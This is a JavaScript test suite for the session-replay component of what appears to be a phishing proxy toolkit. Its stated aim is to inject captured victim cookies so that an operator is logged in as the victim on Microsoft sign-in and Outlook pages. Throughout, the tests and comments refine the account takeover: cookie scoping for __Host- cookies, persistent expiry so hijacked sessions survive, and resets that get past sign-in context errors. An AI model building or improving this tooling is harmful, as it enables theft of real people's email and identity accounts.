'use strict';

// The "open live session" injector: a one-shot endpoint that plants the captured
// jar and 302s into the phish host so the operator lands logged in as the victim.
// It must (a) carry the https port, (b) serve from the base domain so a
// `Domain=<base>` cookie is accepted, and (c) emit host-only cookies without a
// Domain attribute.

const test = require('node:test');
const assert = require('node:assert');
const http = require('node:http');

const { LiveSessionStore } = require('../src/main/export');

function get(url) {
  return new Promise((resolve, reject) => {
    // Dial loopback and send Host: the injector URL carries a real name
    // (`sable.test`, a phish subdomain) that does not resolve in tests.
    const u = new URL(url);
    const req = http.get({ host: '127.0.0.1', port: u.port, path: u.pathname + u.search, headers: { host: u.host } }, (res) => {
      let body = ''; res.on('data', (d) => { body += d; });
      res.on('end', () => resolve({ status: res.statusCode, location: res.headers.location, body, setCookie: [].concat(res.headers['set-cookie'] || []) }));
    });
    req.on('error', reject);
  });
}

test('live session plants every cookie and warms the target', async () => {
  const store = new LiveSessionStore();
  await store.start();
  const token = store.register({
    cookies: [
      { name: 'ESTSAUTH', value: 'v', domain: 'sable.test', path: '/', secure: true },
      { name: 'fpc', value: 'w', path: '/', secure: true, phishHost: 'login.sable.test' }
    ],
    targetUrl: 'https://login.sable.test:8443/'
  });

  const url = store.url(token);
  assert.ok(url.startsWith('http://'), 'loopback fallback stays plain http');

  const res = await get(url);
  assert.strictEqual(res.status, 200, 'an HTML warm-up page, not a bare 302');
  assert.match(res.body, /location\.replace\(/, 'the page navigates to the target itself');
  assert.match(res.body, /https:\/\/login\.sable\.test:8443\//, 'the target keeps the phish port');
  // The target also carries the planted jar's name list so the proxy can expire
  // stale cookies from a previous replay on the target host.
  assert.match(res.body, /__keep=ESTSAUTH%2Cfpc/, 'target carries the __keep list');
  // A work entry still warms the authorize/app document itself.
  assert.ok(JSON.parse(/var W=(.*?),R=/.exec(res.body)[1]).includes('login.sable.test'), 'work warms the target');
  assert.ok(res.setCookie.some((c) => c.startsWith('ESTSAUTH=v') && /Domain=sable\.test/i.test(c)), 'domain cookie is scoped to the base');
  assert.ok(res.setCookie.some((c) => c.startsWith('fpc=w') && !/Domain=/i.test(c)), 'host-only cookie carries no Domain');

  const again = await get(url);
  assert.strictEqual(again.status, 410, 'the token is single-use');
  await store.stop();
});

test('a consumer entry warms an inert subresource, not the authorize document', async () => {
  // Pre-fetching the MSA authorize document made the flow render the sign-in
  // context twice and the password POST then died on `contextID ... matching
  // cookie`; the warm-up must be a subresource for a consumer replay.
  const store = new LiveSessionStore();
  await store.start();
  const token = store.register({
    consumer: true,
    cookies: [{ name: '__Host-MSAAUTH', value: 'v', path: '/', secure: true }],
    targetUrl: 'https://loginp.sable.test:8443/consumers/oauth2/v2.0/authorize?client_id=x'
  });
  const res = await get(store.url(token));
  assert.strictEqual(res.status, 200);
  assert.match(/var W=(.*?),R=/.exec(res.body)[1], /favicon\.ico"/, 'warm-up is the inert subresource');
  assert.match(/,R=(.*?),d=/.exec(res.body)[1], /authorize/, 'the reset still targets the authorize landing');
  assert.match(/,R=(.*?),d=/.exec(res.body)[1], /__keep(%3D|=)/, 'the landing still carries the jar list');
  await store.stop();
});

test('a replay hands the app a cold-start nonce', async () => {
  // A second replay in a used profile 401-looped on the previous boot's OWA
  // shell; the reset carries `cold=1` so the app inject clears the worker once.
  const store = new LiveSessionStore();
  await store.start();
  const token = store.register({
    consumer: true,
    cookies: [{ name: '__Host-MSAAUTH', value: 'v', path: '/', secure: true }],
    targetUrl: 'https://loginp.sable.test:8443/consumers/oauth2/v2.0/authorize?client_id=x'
  });
  const res = await get(store.url(token));
  const r = JSON.parse(`"${/R="(.*?)",d=/.exec(res.body)[1]}"`);
  assert.match(r, /^https:\/\/loginp\.sable\.test:8443\/\.sable\/reset\?cold=1&to=/);
  assert.match(decodeURIComponent(r.split('to=')[1]), /authorize/);
  await store.stop();
});

test('a work replay also carries the cold-start nonce', async () => {
  const store = new LiveSessionStore();
  await store.start();
  const token = store.register({
    cookies: [{ name: 'ESTSAUTH', value: 'v', domain: 'sable.test', path: '/', secure: true }],
    targetUrl: 'https://outlook.sable.test:8443/mail/'
  });
  const res = await get(store.url(token));
  const r = JSON.parse(`"${/R="(.*?)",d=/.exec(res.body)[1]}"`);
  assert.match(r, /^https:\/\/outlook\.sable\.test:8443\/\.sable\/reset\?cold=1&to=/);
  await store.stop();
});

test('an expired token answers 410', async () => {
  let now = 1000;
  const store = new LiveSessionStore({ ttlMs: 100, clock: () => now });
  await store.start();
  const token = store.register({ cookies: [], targetUrl: 'https://login.sable.test/' });
  now += 5000;
  const res = await get(store.url(token));
  assert.strictEqual(res.status, 410);
  await store.stop();
});

test('a tls option makes the endpoint https (Secure cookies need it)', () => {
  const store = new LiveSessionStore({ tls: { key: 'k', cert: 'c' }, host: 'sable.test' });
  assert.ok(store.url('t').startsWith('https://sable.test:'));
});

// A session cookie dies with the browser, so closing the replay tab and
// reopening the site logged the operator out. Every planted cookie must carry a
// future expiry instead.
test('planted cookies are persistent, not session cookies', async () => {
  const now = Date.UTC(2026, 0, 2, 3, 4, 5);
  const store = new LiveSessionStore({ ttlMs: 60000, clock: () => now, persistMs: 12 * 3600e3 });
  await store.start();
  const token = store.register({
    cookies: [{ name: 'ESTSAUTH', value: 'v', domain: 'sable.test', path: '/', secure: true }],
    targetUrl: 'https://login.sable.test:8443/'
  });
  const res = await get(store.url(token));
  const cookie = res.setCookie.find((c) => c.startsWith('ESTSAUTH='));
  assert.ok(cookie, 'the cookie is planted');
  const exp = /Expires=([^;]+)/.exec(cookie);
  assert.ok(exp, 'the cookie carries an Expires');
  assert.strictEqual(Date.parse(exp[1]), now + 12 * 3600e3, 'a capture with no lifetime gets the full horizon');
  assert.match(cookie, /Max-Age=43200/, 'and a matching Max-Age');
  await store.stop();
});

test('a captured lifetime is honoured, floored so a short nonce survives the replay', async () => {
  const now = Date.UTC(2026, 0, 2, 3, 4, 5);
  const store = new LiveSessionStore({ clock: () => now, persistMs: 12 * 3600e3, minPersistMs: 60e3 });
  await store.start();

  const longToken = store.register({
    cookies: [{ name: 'a', value: '1', path: '/', secure: true, maxAge: 86400 }],
    targetUrl: 'https://login.sable.test/'
  });
  const shortToken = store.register({
    cookies: [{ name: 'b', value: '2', path: '/', secure: true, maxAge: 30 }],
    targetUrl: 'https://login.sable.test/'
  });
  const longRes = await get(store.url(longToken));
  const shortRes = await get(store.url(shortToken));
  const expOf = (setCookie, name) => Date.parse(/Expires=([^;]+)/.exec(setCookie.find((c) => c.startsWith(`${name}=`)))[1]);

  assert.strictEqual(expOf(longRes.setCookie, 'a'), now + 86400e3, 'a real long lifetime is kept as captured');
  assert.strictEqual(expOf(shortRes.setCookie, 'b'), now + 60e3, 'a 30s nonce is floored to minPersistMs');
  await store.stop();
});

test('a copied link keeps its longer window even when the store default is short', async () => {
  let now = 1000;
  const store = new LiveSessionStore({ ttlMs: 50, clock: () => now });
  await store.start();
  const token = store.register({ cookies: [], targetUrl: 'https://login.sable.test/', ttlMs: 5000 });
  now += 1000;
  const res = await get(store.url(token));
  assert.strictEqual(res.status, 200, 'still usable past the store default');
  await store.stop();
});

test('a replay clears the stale proxy session cookie before planting', async () => {
  const now = Date.UTC(2026, 0, 2, 3, 4, 5);
  const store = new LiveSessionStore({ clock: () => now, persistMs: 12 * 3600e3 });
  await store.start();
  const token = store.register({
    cookies: [{ name: 'ESTSAUTH', value: 'v', domain: 'sable.test', path: '/', secure: true }],
    targetUrl: 'https://login.sable.test/',
    sidName: '__sable_sid_microsoft',
    sidDomain: 'sable.test'
  });
  const res = await get(store.url(token));
  const sidClear = res.setCookie.find((c) => c.startsWith('__sable_sid_microsoft='));
  assert.ok(sidClear, 'the replay clears the proxy session cookie');
  assert.match(sidClear, /Max-Age=0/);
  assert.match(sidClear, /Domain=sable\.test/);
  assert.ok(res.setCookie.some((c) => c.startsWith('ESTSAUTH=v') && /Domain=sable\.test/i.test(c)), 'planted cookie still set');
  await store.stop();
});

// A long-lived lab accumulates a fat cookie jar and the browser sends all of it
// to the injector too; the 16 KB default made the one-shot link itself 431.
test('a fat cookie header does not 431 the injector', async () => {
  const store = new LiveSessionStore();
  await store.start();
  const token = store.register({ cookies: [{ name: 'x', value: 'y', path: '/', secure: true }], targetUrl: 'https://login.sable.test/' });
  const fat = Array.from({ length: 400 }, (_, i) => `esctx-${i}=${'a'.repeat(80)}`).join('; ');
  assert.ok(fat.length > 16384, 'test header must exceed the old cap');
  const u = new URL(store.url(token));
  const res = await new Promise((resolve, reject) => {
    const req = http.get({ host: u.hostname, port: u.port, path: u.pathname, headers: { cookie: fat } }, (r) => {
      r.resume();
      resolve({ status: r.statusCode });
    });
    req.on('error', reject);
  });
  assert.strictEqual(res.status, 200);
  await store.stop();
});

// A __Host- cookie cannot carry a Domain, so it only ever exists on the exact
// host that set it. Serving the injector from the apex put MSA's
// __Host-MSAAUTH on the apex while the sign-in app lives on a subdomain, and
// every consumer replay parked on the password page with the jar applied.
test('the injector is served from the target host, not the apex', async () => {
  const store = new LiveSessionStore({ host: 'sable.test' });
  await store.start();
  const token = store.register({ cookies: [], targetUrl: 'https://loginp.sable.test:8443/consumers/x' });
  assert.match(store.url(token), /^http:\/\/loginp\.sable\.test:\d+\/open\//);
  await store.stop();
});

test('an off-domain or missing target falls back to the apex', async () => {
  const store = new LiveSessionStore({ host: 'sable.test' });
  const a = store.register({ cookies: [], targetUrl: 'https://collector.other.test/' });
  assert.match(store.url(a), /^http:\/\/sable\.test:/);
  const b = store.register({ cookies: [] });
  assert.match(store.url(b), /^http:\/\/sable\.test:/);
});

test('a __Host- cookie is planted host-only at Path=/ even with a captured domain', async () => {
  const store = new LiveSessionStore({ host: 'sable.test' });
  await store.start();
  const token = store.register({
    cookies: [
      { name: '__Host-MSAAUTH', value: 'v', domain: 'sable.test', path: '/mail', secure: true },
      { name: '__Secure-X', value: 'w', domain: 'sable.test', path: '/' }
    ],
    targetUrl: 'https://loginp.sable.test/'
  });
  const res = await get(store.url(token));
  const host = res.setCookie.find((c) => c.startsWith('__Host-MSAAUTH=v'));
  const sec = res.setCookie.find((c) => c.startsWith('__Secure-X=w'));
  assert.ok(host, 'the __Host- cookie is planted');
  assert.match(host, /; Path=\/;/, 'forced to Path=/');
  assert.doesNotMatch(host, /Domain=/i, '__Host- carries no Domain');
  assert.match(sec, /Domain=sable\.test/i, '__Secure- keeps its Domain');
  await store.stop();
});
